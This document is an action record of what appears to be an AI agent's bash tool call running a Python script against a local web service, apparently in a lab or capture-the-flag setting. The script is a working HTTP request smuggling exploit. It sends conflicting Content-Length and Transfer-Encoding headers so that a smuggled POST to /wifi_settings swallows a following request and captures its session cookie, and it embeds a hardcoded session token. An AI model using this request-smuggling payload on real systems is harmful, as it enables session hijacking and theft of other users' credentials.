# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, time, re\n\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\n\ndef rd(sock,tmo=5):\n    sock.settimeout(tmo); buf=b''\n    try:\n        while True:\n            c=sock.recv(4096)\n            if not c: break\n            buf+=c\n    except socket.timeout: pass\n    sock.close(); return buf\n\n# Self-test of cookie capture: smuggle POST /wifi_settings with CL:0, then send victim-like request; victim headers become body of the smuggled POST\ninner=(\n 'POST /wifi_settings HTTP/1.1\\r\\n'\n 'Host: 127.0.0.1:32862\\r\\n'\n 'Content-Type: application/x-www-form-urlencoded\\r\\n'\n 'Content-Length: 0\\r\\n'\n '\\r\\n')\nbody=('0\\r\\n\\r\\n'+inner).encode()\ndata=(f'POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\ns=socket.create_connection(('127.0.0.1',32862),timeout=5)\ns.sendall(data); time.sleep(0.6)\ns.sendall(b'GET /dashboard HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session='+COOKIE.encode()+b'\\r\\n\\r\\n')\nb=rd(s)\nopen('/tmp/hrs_capture_test.bin','wb').write(b)\nprint('len',len(b), 'cookie reflected:', COOKIE.encode() in b)\nstarts=[m.start() for m in re.finditer(rb'HTTP/1\\.1 \\d{3}', b)]\nfor j,st in enumerate(starts):\n    e=starts[j+1] if j+1\u003clen(starts) else len(b)\n    print('resp',j+1,b[st:st+120].decode(errors='replace').replace('\\n',' | '))\nEOF"},"identifier":"cookie_capture_selftest"}
```

